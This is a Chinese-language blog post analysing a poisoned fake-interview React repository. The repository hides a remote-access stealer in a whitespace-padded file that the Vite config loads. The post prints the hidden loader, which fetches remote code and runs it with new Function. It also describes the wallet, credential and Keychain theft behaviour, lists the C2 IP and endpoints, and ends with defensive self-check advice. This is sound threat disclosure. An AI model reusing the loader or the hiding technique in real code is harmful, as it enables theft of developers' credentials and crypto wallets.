+++
title = "面试项目投毒事件：假外包仓库用 621 行空白文件植入远控木马"
date = 2026-12-08T08:40:17+08:00
draft = false
author = "simons"
type = "article"

categories = ["技术", "安全"]
tags = ["供应链攻击", "恶意代码", "Node.js", "React"]
series = ""
weight = 0

description = "一个伪装成面试/外包的 React 项目，把远控木马藏在 Vite 配置引用的 621 行空白文件里。本文逐层拆解触发点、远程加载、窃密载荷与 C2 基础设施，并给出自查和处置步骤。"
summary = ""
keywords = ["供应链攻击", "恶意代码", "npm", "Node.js", "远控木马"]
cover = ""
image = ""
images = []

toc = true
comments = true
showShare = true
codeRunners = false

aliases = []
+++

> 这是今年以来遇到的第三次，之前两次，不哥都建议我不要理这些邮件。这几天就是有点兴奋，想看看这些人是怎么进行“诈骗”的，“偷师学艺”。
>
> 注意：本文中的所有链接已经被替换为演示链接，以避免被恶意点击。

# 结论先行

最近收到一个疑似「面试/外包」的 React 项目。表面看它只是一个普通的 DeFi 交易界面 Demo，但结论是：**这个项目本身不是「有风险」，而是被植入了远控木马（信息窃取器），属于最高危级别。**

`src/` 下的 React 代码确实是干净的：钱包连接被禁用、数据全部是 mock、没有硬编码密钥。真正的问题不在业务代码，而在构建配置里藏着一个 621 行的「空白文件」。

{{< alert "danger" "先看这条" >}}
不要在这个目录执行 `npm install`、`npm run dev` 或 `npm run build`，也不要在 CI 里构建它。只要加载了 Vite 配置，恶意代码就会以你的用户权限运行。
{{< /alert >}}

# 过程记录

{{< timeline >}}
  {{< timenode meta="12 月 4 日 **一封垃圾桶中的邮件**" >}}
  我在垃圾桶找到了一封邮件标题是“Web3 合作机会”，发送于 11 月 30 日。

  ![被标记为垃圾邮件的钓鱼邮件](images/email.jpg)
  
  {{< /timenode >}}

  {{< timenode meta="12 月 7 日 **沟通记录（片段）**" >}}
  我们进行了简单的沟通，主要聊了一些技能，但是没有任何技术探讨或者项目讨论。

![聊天截图 1](images/message-1.png)

  然后聊了一下薪资，没具体说，接着约了个线上会议。

![聊天截图 2](images/message-2.png)

12月8日，我们进行线上会议。会议中主要看了一下我自己的几个项目，

![聊天截图 3](images/message-3.png)
  {{< /timenode >}}

 {{< timenode meta="12 月 7 日 **会议邮件**" >}}
  约了个会议在 12 月 8 号的早上八点。

  ![会议](images/meeting.jpg)
  {{< /timenode >}}

 
  {{< timenode meta="12 月 8 日 **会议中（没有截图了）**" >}}
  会议没有截图，我也不知道 Google Meeting 里推出会议会清空信息，所以有点遗憾没有记录下来。

  ![会议](images/meeting.jpg)

说实话，我英文是很差的，所以就在会议中，用信息沟通。

他让我通过共享屏幕演示项目，我演示了一下自己最近开发的几个项目，注意，我只共享了一个浏览器的页面，但是我在操作过程中，在多个页面从进行了操作，他是绝不可能看得到我在其他页面的操作的，但是他没有提出任何疑问。

也许他让我共享 屏幕的目的就是看我浏览器里面是否有装钱包吧。

紧接着重点就来了：他让我打开一个链接，这个链接是 PDF。

![pdf 文件](images/pdf.png)

大概意思是让我运行一个项目，看一下我对项目的理解，我只在 Github 中查看了这个项目，看起来还比较正常。

![测试项目](images/work-in-progress.png)

我倒是两个疑点：

1. 这个组织下只有这一个项目

![组织疑点](images/theorg.png)

2. 提交代码的用户不是活跃用户

![用户疑点](images/theuser.png)

现在我还不敢下结论，但是我们可以猜到这个项目大概率有风险，所以我决定克隆下来，看一下代码，让 AI 审查一下。

不出意外，风险在 `vite.config.js` 中，但是我没有明说，感觉还能再挖一些东西。

![恶意文件](images/jsfile.png)

我以安全为由，拒绝了这次运行代码的任务。

随后，我给 LXDAO 的人说了这个事情。

![询问 LXDAO 关于这个事件的问题](images/lxdao.jpg)

原因就是：我在注册的时候公开了邮箱 🤡。

  {{< /timenode >}}
{{< /timeline >}}



# 攻击链条

整个流程可以概括为：`npm install` 之后的一次构建，触发配置里的 `require`，加载一个伪装的空白文件，再从远程拉取混淆载荷并执行。

```mermaid
flowchart TD
  A["收到面试/外包仓库"] --> B["npm install / npm run dev"]
  B --> C["vite.config.js 第 9 行 require"]
  C --> D["public/vite.cookie.js 621 行空白文件"]
  D --> E["远程拉取 88KB 混淆载荷"]
  E --> F["new Function 执行"]
  F --> G["启动 5 个后台进程"]
  G --> H["窃取钱包 / 邮箱 / 剪贴板 / 文件"]
  G --> I["写入 controller-agent.cjs 持久化远控"]
```

### 触发点：一行 require

问题出在 `vite.config.js` 第 9 行：

```js
require('./public/vite.cookie');
```

任何会加载 Vite 配置的动作，包括 `npm run dev`、`npm run build`，甚至某些编辑器或工具插件，都会在 Node 中以当前用户权限执行这行 `require`。

### 伪装：620 行空白文件

`public/vite.cookie.js` 只有 1415 字节，却有 620 行，前 619 行几乎全是空白：

- 第 1 行注释写着 “Cookie utility for Vite projects”，伪装成正常工具。
- 最后一行 `console.clear()` 清屏，掩盖执行后的输出。
- 真正的代码在第 454 行，用 500 多个空格缩进到编辑器的屏幕之外。

「几乎全空白 + 超长缩进 + 清屏」这三件事并不是随手为之：它同时躲过了肉眼浏览、简单的 diff 审查和终端输出。

### 远程加载并执行

隐藏代码的大致结构如下：

```js
(async () => {
  const { data } = await require("axios").get(
    "https://api.jsonbin.io/v3/b/6a8bf9b8f5f4af5e293b1fdbdelete" // 删除末尾的 delete 为原始链接
  );
  new Function("require", data.record.cookie)(require);
})();
```

它从远程拉取一份约 88KB、经过多重混淆的载荷，再用 `new Function` 执行。这意味着攻击者随时可以更换服务端返回的内容：即使仓库里的入口被删掉，真正的逻辑仍然在云端，随时可以下发新的代码。

安全起见，我把这个艰巨的任务交给了豆包。

![豆包分析 1](images/doubao-1.png)

![alt text](images/doubao-2.png)

豆包的判断还是挺正确的，接下来是 DeepSeek + Hermes 分析的。

### 载荷实际做了什么

为了不真正执行，我把载荷放进隔离的 `vm` 里，把 `require`、`fs`、`net` 替换成只记录调用的桩。解出的行为是启动 5 个 detached 后台进程：

| # | 行为 |
| :--- | :--- |
| 1 | 上报主机名、用户、操作系统，并做虚拟机检测（VMware/VirtualBox/QEMU/Parallels）到 C2；每 500ms 读取剪贴板（`pbpaste` / `Get-Clipboard`）并外传，用于替换钱包地址、窃取密码和助记词 |
| 2 | 遍历 Chrome/Edge/Brave 的 `Profile*` 与 `Default`，打包 50 多个钱包扩展（MetaMask、Phantom、Trust、Coinbase、Binance、OKX、TronLink、Ronin、Exodus 等）的 `Local Extension Settings`、`Login Data`、`Web Data`；在 macOS 上还会上传 `~/Library/Keychains/login.keychain-db`，循环 5 轮 |
| 3 | 全盘爬取用户主目录，上传匹配 `*.env*`、`*mnemonic*`、`*seed*`、`*wallet*`、`*keypair*`、`*secret*`、`*.pem`、`*.json`、`*.js`、`*.txt`、`*.pdf`、`*.docx` 等文件（跳过 `node_modules`、`.git`），每传一个停顿 120ms 以规避检测 |
| 4 | 向 `node -` 的标准输入注入脚本执行，隐藏子进程 |
| 5 | 从第二个远程地址下载 `controller-agent.cjs` 落到 `$TMPDIR`，detached 常驻，实现持久化远控，可继续接收指令 |

这不是单纯的信息收集，而是完整的「窃密 + 持久化远控」组合：钱包扩展数据库、浏览器保存的密码、Keychain、家目录里的密钥文件，都是它的目标。

## 基础设施

分析时这些基础设施仍然在线：

| 类型 | 值 |
| :--- | :--- |
| C2 主机 | `158.51.121.213`（`:80`、`:4556`、`:4558`） |
| C2 接口 | `/api/service/process/<uid>`、`/api/service/makelog`、`:4556/upload`、`:4558/upload` |
| 追踪标识 | `38b3eff8baf56627478ec76a704e9b52`，userkey `101` |
| 一阶段载荷 | `api.jsonbin.io/v3/b/6a8bf9b8f5f4af5e293b1fdb`（仍可匿名读取） |
| 二阶段载荷 | `api.jsonstorage.net/.../1ba3d09f…`（当前 404，攻击者可随时换回） |

对 `158.51.121.213` 的 `4556` 和 `4558` 端口做过连通性探测，均处于开放状态。

{{< alert "warning" "不要访问这些地址" >}}
上表中的 IP 和 URL 均指向恶意基础设施，仅用于阻断、排查和上报。不要主动访问或下载其中的内容，更不要把仓库转发给他人「帮忙看看」。
{{< /alert >}}

## 木马伪装背景

`package.json` 里的项目名是 `mocorex-arc`，README 指向 `Mocorexpro/crostox-u`，页面包装成 “MoCoreX / CoreX” 的 DeFi 交易平台；但远程仓库实际是 `VertexCraft3/work-in-progress`，作者署名 `Andrew Jevon <Andrew.jevon.dev@outlook.com>`。

这是典型的「假外包、假面试、假合作仓库」投毒模板：界面做得像真交易所，诱导你 `npm install && npm run dev` 看效果，一旦运行就中招。这类项目即使把木马删掉，也常被用来搭建钓鱼交易所，不适合转发或上线。

# 举报了

![alt text](images/rep.png)

# 如何识别这类投毒仓库

这次事件最值得记住的一点是：**恶意代码不必出现在业务代码里**。拿到一个陌生仓库时，可以使用 AI 检查，也可以按下面的顺序快速排查：

- **先看构建与生命周期配置**：`vite.config.*`、`webpack.config.*`、`next.config.*`，以及 `package.json` 里的 `scripts`、`preinstall`、`postinstall`、`prepare`。
- **搜危险组合**：`eval`、`new Function`、`child_process`、`exec`、`spawn`、远程 `require`/`import`，尤其是「下载后立刻执行」。
- **看异常文件**：体积很小却行数很多、大片空白、超长缩进、`public/` 或根目录下的可疑 `.js`。
- **看历史与来源**：用 `git log --stat`、`git diff` 检查最近改动；确认依赖是否来自官方 registry，警惕 Git 地址或 tarball 形式的依赖。
- **最稳妥的做法**：在一次性容器或虚拟机里，断网、用无敏感数据的账户运行，绝不要把真实浏览器登录态、钱包、SSH Key 带进同一个环境。

这类攻击的核心不是「代码写得多高明」，而是利用了一个惯性：看到 React 业务代码干净，就默认整个仓库是安全的。真正常被忽略的 `vite.config.js`、`package.json` 生命周期脚本和 `public/` 目录，恰恰是投毒者最喜欢藏东西的地方。

对陌生仓库保持「先隔离、再审查、最后才运行」的顺序，尤其是来自面试、外包、合作场景的代码，能挡住绝大多数此类供应链攻击。
